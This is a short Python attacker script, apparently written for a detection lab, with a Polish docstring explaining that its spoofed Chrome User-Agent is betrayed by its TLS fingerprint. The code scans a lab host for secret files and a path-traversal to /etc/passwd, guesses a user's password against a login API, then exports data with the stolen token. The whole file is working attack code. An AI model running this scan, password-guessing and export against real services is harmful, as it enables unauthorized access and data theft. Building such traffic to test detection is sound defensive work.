"""Atakujący dla labu 26/06: skan ścieżek po HTTP, zgadywanie hasła po HTTPS (jedno połączenie keep-alive), eksport danych.
Podszywa się pod User-Agent Chrome — ale uzgodnienie TLS (JA4) zdradza bibliotekę Pythona."""
import http.client
import json
import ssl
import time

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36"
H = {"User-Agent": UA, "Content-Type": "application/json"}
for p in ["/.env", "/.git/config", "/actuator/env", "/wp-login.php", "/static/../../../etc/passwd"]:
    c = http.client.HTTPConnection("app", 8080, timeout=10)
    c.request("GET", p, headers={"User-Agent": UA})
    c.getresponse().read()
    c.close()
    time.sleep(0.3)
time.sleep(2)
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
c = http.client.HTTPSConnection("app", 8443, context=ctx, timeout=10)
token = None
for haslo in ["haslo123", "Lato2026!", "qwerty", "Wiosna2026!", "Jesien2026!", "admin1", "ola2026", "Zima2025!", "Sklep123", "Haslo2026!", "Zima2026!"]:
    c.request("POST", "/api/login", body=json.dumps({"user": "ola", "haslo": haslo}), headers=H)
    r = c.getresponse()
    body = json.loads(r.read())
    if r.status == 200:
        token = body["token"]
        break
    time.sleep(0.2)
c.close()
time.sleep(3)
c = http.client.HTTPSConnection("app", 8443, context=ctx, timeout=30)
c.request("GET", "/api/export", headers=dict(H, Authorization="Bearer " + str(token)))
print(len(c.getresponse().read()))
